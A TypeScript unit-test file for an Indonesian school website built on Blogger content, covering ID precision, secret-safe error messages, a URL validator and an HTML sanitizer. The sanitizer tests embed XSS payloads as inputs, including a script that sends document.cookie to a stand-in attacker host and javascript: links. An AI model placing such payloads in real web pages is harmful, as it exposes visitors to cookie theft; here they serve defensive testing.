import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { getRequiredBloggerCredentials, parsePublicEnv } from "../../lib/env.ts";
import { sanitizeUrl } from "../../lib/security/safe-url.ts";
import { sanitizeBloggerHtml } from "../../lib/security/sanitize-html.ts";

describe("Environment & Blogger String ID Contract", () => {
  it("mempertahankan 19-digit Blogger ID utuh sebagai string tanpa kehilangan presisi", () => {
    const candidateId = "2458151230908710000";
    const postCandidateId = "2272529838626729369";

    // Bukti mengapa Number() dilarang untuk ID Blogger 19 digit
    assert.notEqual(String(Number(postCandidateId)), postCandidateId);

    const creds = getRequiredBloggerCredentials({
      BLOGGER_BLOG_ID: candidateId,
      BLOGGER_API_KEY: "dummy-test-placeholder",
    });

    assert.equal(creds.blogId, candidateId);
    assert.equal(typeof creds.blogId, "string");
  });

  it("menolak BLOGGER_BLOG_ID non-numerik atau kosong tanpa membocorkan secret", () => {
    assert.throws(
      () =>
        getRequiredBloggerCredentials({
          BLOGGER_BLOG_ID: "invalid-id",
          BLOGGER_API_KEY: "secret-should-not-appear",
        }),
      (err: unknown) => {
        assert(err instanceof Error);
        assert.equal(err.message.includes("secret-should-not-appear"), false);
        return true;
      },
    );
  });

  it("memproses konfigurasi publik dengan default aman (content protection false)", () => {
    const pub = parsePublicEnv({});
    assert.equal(pub.NEXT_PUBLIC_SITE_URL, "https://www.sdn2palapi.sch.id");
    assert.equal(pub.NEXT_PUBLIC_CONTENT_PROTECTION, false);
  });
});

describe("Safe URL Validator", () => {
  it("memblokir javascript:, data:, vbscript:, dan protocol-relative //", () => {
    assert.equal(sanitizeUrl("javascript:alert(1)"), null);
    assert.equal(sanitizeUrl("  JaVaScRiPt:alert(document.cookie) "), null);
    assert.equal(sanitizeUrl("data:text/html,<script>alert(1)</script>"), null);
    assert.equal(sanitizeUrl("//evil.example.com/phish"), null);
  });

  it("mengizinkan path internal dan URL HTTPS yang valid", () => {
    assert.equal(sanitizeUrl("/berita"), "/berita");
    assert.equal(
      sanitizeUrl("https://www.sdn2palapi.sch.id/profil"),
      "https://www.sdn2palapi.sch.id/profil",
    );
  });
});

describe("Blogger HTML Sanitizer", () => {
  it("menghapus script, event handler XSS, dan skema javascript: sambil menjaga elemen semantik", () => {
    const maliciousHtml = `
      <h1>Judul Dalam Isi</h1>
      <p onclick="alert('xss')">Selamat datang di <strong>SD Negeri 2 Palapi</strong>.</p>
      <script>fetch('https://evil.test/?c=' + document.cookie)</script>
      <img src="https://blogger.googleusercontent.com/img/b/sample.jpg" onerror="alert(1)" alt="Kegiatan sekolah" />
      <a href="javascript:alert(1)">Tautan Berbahaya</a>
      <a href="https://kemendikdasmen.go.id">Tautan Resmi</a>
      <iframe src="https://evil.example.com/embed"></iframe>
    `;

    const clean = sanitizeBloggerHtml(maliciousHtml);

    assert.equal(clean.includes("<script"), false);
    assert.equal(clean.includes("onclick"), false);
    assert.equal(clean.includes("onerror"), false);
    assert.equal(clean.includes("javascript:"), false);
    assert.equal(clean.includes("evil.example.com"), false);
    // H1 di dalam artikel diturunkan menjadi H2 agar 1 H1 per halaman terjaga
    assert.equal(clean.includes("<h2>Judul Dalam Isi</h2>"), true);
    assert.equal(clean.includes('rel="noopener noreferrer"'), true);
  });
});
